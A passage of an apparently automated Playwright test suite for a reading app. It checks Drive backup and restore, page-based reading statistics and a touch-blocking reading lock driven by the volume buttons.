  await open(a, 'Lamp.epub'); await shown(a); await a.waitForTimeout(500); const re = () => sent.filter((x) => x.mode === 'rewrite').length; await a.evaluate(() => { for (let i = 0; i < 9 && __ns.R.pages < 3; i++) __ns.turn(1); }); await a.waitForTimeout(700);
  const pages = await a.evaluate(() => [__ns.R.page, __ns.R.pages]); await a.evaluate(() => document.querySelector('#top .bulb').click()); await a.waitForFunction(() => !document.querySelector('#plain').hidden).catch(() => {}); const one = re(); for (let i = 0; i < 100 && re() === one; i++) await a.waitForTimeout(150); await a.waitForTimeout(400); const two = re();
  if (pages[0] + 1 < pages[1]) { check('the next page is written ahead', two > one, `${one} ${two} ${pages}`); await a.evaluate(() => __ns.turn(1)); await a.waitForTimeout(500); await a.evaluate(() => document.querySelector('#top .bulb').click()); await a.waitForFunction(() => !document.querySelector('#plain').hidden); check('its bulb answers without asking again', re() === two, `${two} ${re()}`); } else check('a chapter with more pages for this test', false, pages.join());
  await back(a);
  { const two = await a.evaluate(async () => { const f = new Blob(['# Two\n\n' + 'Another small book to be opened from the widget. '.repeat(30)], { type: 'text/plain' }); await __ns.S.putFile('twobook', f); await __ns.S.save('books', 'twobook', { title: 'Two', added: Date.now(), size: f.size, drive: { off: true, title: 'Two.txt' } }); await __ns.openBook([...__ns.S.books].find(([, b]) => b.title === 'The Lamp Keeper')[0]); return true; }); await shown(a); await a.evaluate(() => __openAt('book:twobook')); await a.waitForTimeout(900); check('a widget tap goes from one open book to another', two && await a.evaluate(() => __ns.R.id === 'twobook')); await back(a); }
  // the backup and the way back
  await sync(a); await idle(a); await a.waitForFunction(() => localStorage.getItem('ns-backup')); let baks = [...D.values()].filter((f) => f.appProperties?.nsBackup); check('one backup a day in Nightstand / Backups', baks.length === 1 && D.get(baks[0].parents[0])?.name === 'Backups', JSON.stringify(baks.map((f) => f.name)));
  const id = await a.evaluate(() => [...__ns.S.books].find(([, b]) => b.title === 'The Lamp Keeper')[0]); await a.evaluate(async (id) => { await __ns.S.save('marks', 'keepme', { t: 'hl', book: id, p: 1, o: 0, q: 'lamp', c: 'y' }); __ns.Cloud.addPages('keepme', 7, '2026-01-01'); await __ns.Cloud.backup('Nightstand 2026-01-02'); { const o = JSON.parse(localStorage.getItem('ns-pages')); for (const k in o) { delete o[k].b.keepme; delete o[k].d['2026-01-01']; } localStorage.setItem('ns-pages', JSON.stringify(o)); } await __ns.S.remove('marks', 'keepme'); await __ns.S.save('marks', 'later', { t: 'hl', book: id, p: 1, o: 9, q: 'later', c: 'y' }); }, id); await sync(a); await idle(a); { const f = [...D.values()].find((f) => f.name === 'library.json'), o = JSON.parse(f.body); o.gone['marks/keepme'] = Date.now() + 36e5; f.body = Buffer.from(JSON.stringify(o)); f.mod = clock += 1000; } // the other device's clock runs an hour ahead
  check('the mark is gone everywhere before', !lib().marks.keepme && !!lib().gone['marks/keepme']); await a.click('#sync'); await btn(a, 'Backups of the library').click(); const b0 = a.locator('#sheet button.it', { hasText: /2 Jan/ }); await b0.click(); await b0.click(); a.evaluate(() => __ns.syncNow()); await a.waitForFunction(() => __ns.S.marks.has('keepme')); await a.waitForTimeout(300); await idle(a); await sync(a);
  check('the pages read come back too', await a.evaluate(() => (__ns.Cloud.readDays().sum['2026-01-01'] || 0) >= 7)); check('one tap brings it back on all devices, newer marks stay', !!lib().marks.keepme && !!lib().marks.later && !lib().gone['marks/keepme'], JSON.stringify(Object.keys(lib().marks))); const z = await device('Quiet2'); await z.waitForFunction(() => __ns.S.marks.has('keepme'), null, { timeout: 8000 }).catch(() => {}); check('the other device has it too', await z.evaluate(() => __ns.S.marks.has('keepme') && __ns.S.marks.has('later')));
  { // Drive goes away right after the safety copy: nothing is lost, the next sync takes it there; a book that lives only on another device comes back too
    const f = () => [...D.values()].find((f) => f.name === 'library.json'), has = (n) => a.waitForFunction(async (n) => (await __ns.S.getFile('library'))?.books.faraway?.pct === n, n), edit = async (h) => { await idle(a); await a.waitForTimeout(150); await idle(a); const o = JSON.parse(f().body); h(o); f().body = Buffer.from(JSON.stringify(o)); f().mod = clock += 1000; }; await edit((o) => { o.books.faraway = { title: 'Far away', uri: 'content://x', added: 5, posAt: 5, pct: 60 }; }); await sync(a); await has(60);
    await a.evaluate(() => __ns.Cloud.backup('Nightstand 2026-01-03')); await edit((o) => { o.books.faraway = { title: 'Far away', uri: 'content://x', added: 5, posAt: 6, pct: 10 }; }); await sync(a); await has(10);
    const id3 = [...D.values()].find((f) => f.name === 'Nightstand 2026-01-03.json').id, p = a.evaluate((id) => __ns.Cloud.restore(id), id3); for (let i = 0; i < 400 && [...D.values()].filter((f) => f.appProperties?.nsBackup).length < 5; i++) await a.waitForTimeout(5); down = true; const r = await p; down = false;
    await edit((o) => { o.goal = { at: Date.now(), week: 2, month: 0, year: 0 }; }); await sync(a); await idle(a); check('a restore cut off from Drive is carried there later', lib().books.faraway.pct === 60, JSON.stringify([r, lib().books.faraway])); }
},
// the reading numbers count pages, not time: once, when a page has stood for three seconds
async pages() {
  const a = await device('A'), W = (n) => a.waitForTimeout(n), n = () => a.evaluate(() => Object.values(__ns.Cloud.readDays().sum).reduce((x, y) => x + y, 0)), of = (id) => a.evaluate((id) => __ns.Cloud.pages()[__ns.Cloud.device]?.b[id] || 0, id); await a.emulateMedia({ reducedMotion: 'reduce' });
  await open(a, 'Lamp.epub'); await shown(a); await W(1500); check('a glance is not a page', await n() === 0); await W(2500); const one = await n(), size = await a.evaluate(() => (__ns.R.sec.b - __ns.R.sec.a + 1) / __ns.R.pages); check('a page that stays three seconds counts', one > 0 && Math.abs(one - size) < .02, `${one} ${size}`);
  await W(7500); check('a screen left open adds nothing', await n() === one, `${one} ${await n()}`);
  for (let i = 0; i < 3; i++) { await a.evaluate(() => __ns.turn(1)); await W(200); } for (let i = 0; i < 3; i++) { await a.evaluate(() => __ns.turn(-1)); await W(200); } await W(3600); check('leafing on and back adds nothing', await n() === one, String(await n()));
  await a.evaluate(() => __ns.turn(1)); await W(3600); const two = await n(); check('the next page counts', two > one, `${one} ${two}`);
  await a.reload(); await a.waitForFunction(() => window.__ns?.S.booted); await a.evaluate(() => { if (!__ns.R.id) __ns.openBook([...__ns.S.books][0][0]); }); await shown(a); await W(3800); check('opening the book again does not count the page twice', Math.abs(await n() - two) < .02, `${two} ${await n()}`); await back(a);
  check('the front page says pages', /page/.test(await a.locator('#now').innerText()) && !/min today/.test(await a.locator('#now').innerText()), await a.locator('#now').innerText());
  await a.click('#libStats'); await a.waitForSelector('#sheet .st-line'); const t = await a.locator('#sheet').innerText(); check('the stats say pages, not time', /pages? this week/.test(t.replace(/\s+/g, ' ')) && !/\d (min|h)\b/.test(t), t); await shot(a, 'pages'); await a.evaluate(() => __back());
  await a.click('#libLearn'); await a.waitForFunction(() => window.__learn?.ids().length > 200); await a.evaluate(() => __learn.openLesson(__learn.ids()[3])); await a.waitForSelector('.ln-body p'); await W(7000); const l1 = await of('course'); await W(4000); check('a lesson counts what was on the screen, once', l1 > 0 && l1 < 3 && await of('course') === l1, `${l1} ${await of('course')}`);
  check('a book that moved to Drive takes its pages along', await a.evaluate(() => { const C = __ns.Cloud, P = C.pages()[C.device].b, id = [...__ns.S.books][0][0], n = P[id]; C.moveRead(id, 'x:new'); const Q = C.pages()[C.device].b, ok = n > 0 && Math.abs(Q['x:new'] - n) < .02 && !(id in Q); C.moveRead('x:new', id); return ok; }));
  await a.evaluate(() => { __learn.scroller().scrollTop = 600; }); await W(7000); const l2 = await of('course'); check('and more when it is read on', l2 > l1, `${l1} ${l2}`);
},
// the reading lock: no touch, no back button; the volume buttons turn, the bulb and a held word still answer
async lock() {
  const a = await device('A'), W = (n) => a.waitForTimeout(n), d = await a.context().newCDPSession(a), said = [], cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' };
  await a.emulateMedia({ reducedMotion: 'reduce' }); await a.context().route('https://nightstand-ai.pages.dev/**', (r) => { const q = r.request(); if (q.method() !== 'POST') return r.fulfill({ status: 204, headers: cors }); const b = JSON.parse(q.postData()); if (!b.text) return r.fulfill({ status: 200, headers: cors, contentType: 'application/json', body: '{"s":"x"}' }); return r.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: `data: ${JSON.stringify({ t: b.text })}\n\ndata: {"done":true,"left":9}\n\n` }); });
  await a.exposeFunction('__said', (v) => { said.push(v); }); await a.evaluate(() => { Native.lock = (v) => __said(v); localStorage.setItem('ns-ai-ok', '1'); localStorage.setItem('ns-ai-sess', JSON.stringify({ s: 'x', at: Date.now() })); });
  const T = (type, ...p) => d.send('Input.dispatchTouchEvent', { type, touchPoints: p.map(([x, y], id) => ({ x, y, id })) }), hold = async (x, y, ms) => { await T('touchStart', [x, y]); await W(ms); await T('touchEnd'); await W(350); }, tap = (x, y) => hold(x, y, 40);
  const swipe = async (x, to, y = 400) => { await T('touchStart', [x, y]); for (let i = 1; i < 7; i++) { await T('touchMove', [x + (to - x) * i / 6, y]); await W(16); } await T('touchEnd'); await W(600); }, spot = (q) => a.evaluate((q) => { const r = document.querySelector(q).getBoundingClientRect(); return [r.x + r.width / 2, r.y + r.height / 2]; }, q);
  const at = () => a.evaluate(() => { const R = __ns.R; return R.mode === 'page' ? 'p' + R.pos.p : R.k + '/' + R.page; }), vol = async (n) => { await a.evaluate((n) => __volume(n), n); await W(500); }, on = () => a.evaluate(() => document.querySelector('#rd').classList.contains('locked')), clean = () => a.evaluate(() => document.querySelector('#rd').classList.contains('clean'));
  await open(a, 'Lamp.epub'); await shown(a); await W(400); await a.evaluate(() => { for (let i = 0; i < 9 && __ns.R.pages < 3; i++) __ns.turn(1); }); await W(600);
  const p0 = await at(); await vol(1); check('without the lock the volume buttons turn nothing', await at() === p0);
  await tap(...await spot('#lock')); check('one tap locks, and Android is told', await on() && said.join() === 'true', said.join()); await W(3400); await shot(a, 'locked');
  await swipe(330, 60); await swipe(60, 330); await tap(200, 400); await W(400); check('a swipe and a tap do nothing', await at() === p0 && await clean(), await at());
  await a.evaluate(() => __back()); check('the back button does not close the book', await a.evaluate(() => !!__ns.R.id) && await on());
  await vol(1); const p1 = await at(); await vol(-1); check('volume down goes on, volume up goes back', p1 !== p0 && await at() === p0, `${p0} ${p1} ${await at()}`);
  await a.evaluate(() => { __volume(1); __volume(1); }); await W(900); const p2 = await at(); await vol(-1); await vol(-1); check('two quick presses are two pages', p2 !== p1 && await at() === p0, `${p0} ${p1} ${p2} ${await at()}`);
  const w = await a.evaluate(() => { const B = document.querySelector('#book').getBoundingClientRect(); for (const s of __ns.R.spans) { if (!s._t) continue; const n = document.createTreeWalker(s, 4).nextNode(); for (const m of n.data.matchAll(/\b(lamp|light|keeper|water|house|night|sea|door|the)\b/gi)) { const g = document.createRange(); g.setStart(n, m.index); g.setEnd(n, m.index + m[0].length); const q = g.getBoundingClientRect(); if (q.left > B.left + 5 && q.right < B.right - 5 && q.top > B.top + 60 && q.bottom < B.bottom - 60) return [q.x + q.width / 2, q.y + q.height / 2]; } } });
  await hold(w[0], w[1], 650); await a.waitForFunction(() => !document.querySelector('#def').hidden).catch(() => {}); const bar = await a.evaluate(() => [...document.querySelectorAll('#sel>*')].filter((x) => x.offsetWidth).map((x) => x.textContent).join()); check('a held word shows its meaning, with nothing to mark it', await a.evaluate(() => !document.querySelector('#def').hidden) && bar === 'Explain', bar); await shot(a, 'locked-word');
  await tap(200, 700); check('a tap puts the meaning away', await a.evaluate(() => document.querySelector('#def').hidden) && await clean());
  await hold(w[0], w[1], 650); await vol(1); check('and so does the next page', await at() === p1 && await a.evaluate(() => document.querySelector('#def').hidden && document.querySelector('#sel').hidden)); await vol(-1);
  await tap(...await spot('#keys .bulb')); await a.waitForFunction(() => !document.querySelector('#plain').hidden).catch(() => {}); check('the bulb works', await a.evaluate(() => !document.querySelector('#plain').hidden && document.querySelector('#keys .bulb').classList.contains('lit'))); await shot(a, 'locked-bulb');
  await tap(200, 400); await vol(1); check('the pages turn from there too', await at() === p1 && await clean(), await at()); await vol(-1); await tap(...await spot('#keys .bulb')); check('and gives the page back', await a.evaluate(() => document.querySelector('#plain').hidden));
  await tap(...await spot('#lock')); check('a short tap does not unlock', await on()); await hold(...await spot('#lock'), 800); check('holding the lock unlocks, and Android is told', !await on() && said.join() === 'true,false', said.join());
  await swipe(330, 60); check('the finger turns pages again', await at() === p1, await at()); await vol(-1); check('and the volume buttons do not', await at() === p1);
  await tap(...await spot('#lock')); await a.evaluate(() => __ns.openBook('')); await a.evaluate(() => __goBook('nothing')); check('still locked', await on()); await a.evaluate(() => document.querySelector('#lock').click()); check('a screen reader can unlock', !await on()); await back(a);
  // the original page, also one that is taller than the screen
  await a.click('#add'); await btn(a, 'Google Drive').click(); await btn(a, 'Finance').click(); await btn(a, 'Deep').click(); await btn(a, 'One.pdf').click(); await shown(a); await a.evaluate(() => __ns.setMode('page')); await W(700);
  await tap(...await spot('#lock')); check('a pen draws nothing', await a.evaluate(() => { const s = document.querySelector('#stage svg'), e = (t, x) => s.dispatchEvent(new PointerEvent(t, { pointerType: 'pen', isPrimary: true, bubbles: true, buttons: 1, clientX: x, clientY: 300 })); e('pointerdown', 100); e('pointermove', 130); e('pointermove', 180); const r = !__ns.R.stroke && !__ns.R.tool; e('pointerup', 180); return r && ![...__ns.S.marks.values()].some((m) => m.s?.length); })); await swipe(330, 60); check('the original page stays under a swipe', await at() === 'p1', await at()); await T('touchStart', [150, 300], [250, 400]); await T('touchMove', [80, 200], [320, 500]); await T('touchEnd'); await W(300); check('and under two fingers', await a.evaluate(() => __ns.R.z) === 1);
  const v = await a.evaluate(async () => { const { raw } = await __ns.R.x.raw(1).then((raw) => ({ raw })), r = raw.rows.find((q) => /\p{L}{4}/u.test(q.t)), b = document.querySelector('#stage').getBoundingClientRect(), k = b.width / __ns.R.pw; return [b.left + (r.x0 + 12) * k, b.top + (r.y - r.size * .3) * k]; }); await hold(v[0], v[1], 750); await a.waitForFunction(() => !document.querySelector('#def').hidden, null, { timeout: 4000 }).catch(() => {}); check('a word of the original page has its meaning', await a.evaluate(() => !document.querySelector('#def').hidden)); await tap(200, 560); check('nothing lies over the page', await a.evaluate(() => document.querySelector('#sheet').hidden && document.querySelector('#sel').hidden));
  if (await a.evaluate(() => __ns.R.N > 1)) { await vol(1); check('volume down: next original page', await at() === 'p2', await at()); await vol(-1); check('volume up: the one before', await at() === 'p1', await at());
    await a.setViewportSize({ width: 800, height: 390 }); await W(700); const y = () => a.evaluate(() => Math.round(document.querySelector('#orig').scrollTop)); const y0 = await y(); await vol(1); const y1 = await y(); check('a page taller than the screen is first read to its end', y1 > y0 && await at() === 'p1', `${y0} ${y1} ${await at()}`); for (let i = 0; i < 12 && await at() === 'p1'; i++) await vol(1); check('then the next one, from its top', await at() === 'p2' && await y() === 0, `${await at()} ${await y()}`); await vol(-1); check('and back to the end of the one before', await at() === 'p1' && await y() > 0, `${await at()} ${await y()}`); await a.setViewportSize({ width: 390, height: 800 }); await W(400); }
  await a.evaluate(() => document.querySelector('#lock').click()); await back(a);
  // a lesson and a news story
  const page = () => a.evaluate(() => Math.round([window.__news, window.__learn].find((x) => x?.active()).scroller().scrollTop)), inS = (host, q) => a.evaluate(([h, q]) => { const r = document.querySelector(h).shadowRoot.querySelector(q).getBoundingClientRect(); return [r.x + r.width / 2, r.y + r.height / 2]; }, [host, q]);
  await a.click('#libLearn'); await a.waitForFunction(() => window.__learn?.ids().length > 200); check('the list of lessons has no lock', await a.evaluate(() => { const b = document.querySelector('#learn').shadowRoot.querySelector('.lockb'); return b.hidden && !b.offsetWidth; })); await a.evaluate(() => __learn.openLesson(__learn.ids()[3])); await a.waitForSelector('.ln-body p'); await W(400);
  await tap(...await inS('#learn', '.lockb')); await tap(...await inS('#learn', '.ic')); await swipe(200, 200, 600); await T('touchStart', [200, 600]); for (const y of [500, 400, 300]) { await T('touchMove', [200, y]); await W(16); } await T('touchEnd'); await W(400); await a.evaluate(() => __back()); check('a lesson stays where it is', await page() === 0 && await a.evaluate(() => __learn.active()), String(await page())); await shot(a, 'locked-lesson');
  await vol(1); const l1 = await page(); await vol(-1); check('volume moves the lesson a screen at a time', l1 > 300 && await page() === 0, String(l1)); await hold(...await inS('#learn', '.lockb'), 800); await a.evaluate(() => { __back(); __back(); });
  check('Android was told each time', said.filter((x) => x).length === said.filter((x) => !x).length && said.length >= 8, said.join());
  await a.evaluate(() => { const st = (i) => ({ id: 's' + i, region: 'india', source: 'Mint', title: 'Story number ' + i, summary: 'Some long words about the market. '.repeat(90), link: 'https://news.google.com/x' + i, at: Date.now() }); return import('./news.js').then(async (N) => { localStorage.setItem('ns-news-v1', JSON.stringify({ day: N.editionDay(), at: Date.now(), india: [st(1)], global: [st(2)], tabs: {}, read: {} })); __ns.openNews().then(() => 0); }); }); await a.locator('.nw-card').first().click(); await a.locator('.nw-body p').first().waitFor(); await W(500);
  await tap(...await inS('#news', '.lockb')); await tap(...await inS('#news', '.ic')); const q = await a.locator('.nw-actions .nw-pill').nth(1).boundingBox(); await tap(q.x + 20, q.y + 10); check('a news story stays open and its buttons rest', await a.evaluate(() => __news.active() && document.activeElement?.tagName !== 'INPUT')); await vol(1); check('volume moves the story', await page() > 200, String(await page())); await vol(-1);
  await tap(...await inS('#news', '.bulb')); await a.waitForFunction(() => document.querySelector('#news').shadowRoot.querySelector('.bulb').classList.contains('lit')).catch(() => {}); check('the bulb of the story works', await a.evaluate(() => document.querySelector('#news').shadowRoot.querySelector('.bulb').classList.contains('lit'))); await shot(a, 'locked-news'); await hold(...await inS('#news', '.lockb'), 800); check('unlocked at the end', said.at(-1) === false);
},
};
await tests[part]().catch((e) => { fails.push('stopped early'); console.log('STOPPED', e.message.slice(0, 400), e.stack.match(/drive\.mjs:\d+:\d+/)?.[0]); });
check('no errors on any page', !errs.length, '\n' + errs.join('\n')); await br.close(); srv.close(); if (process.env.GITHUB_ACTIONS && fails.length) console.log(`::error title=${part}::${fails.join('; ').replace(/\s+/g, ' ').slice(0, 900)}`); console.log('RESULT', fails.length ? 'FAIL ' + fails.join('; ') : 'PASS'); process.exit(fails.length ? 1 : 0);
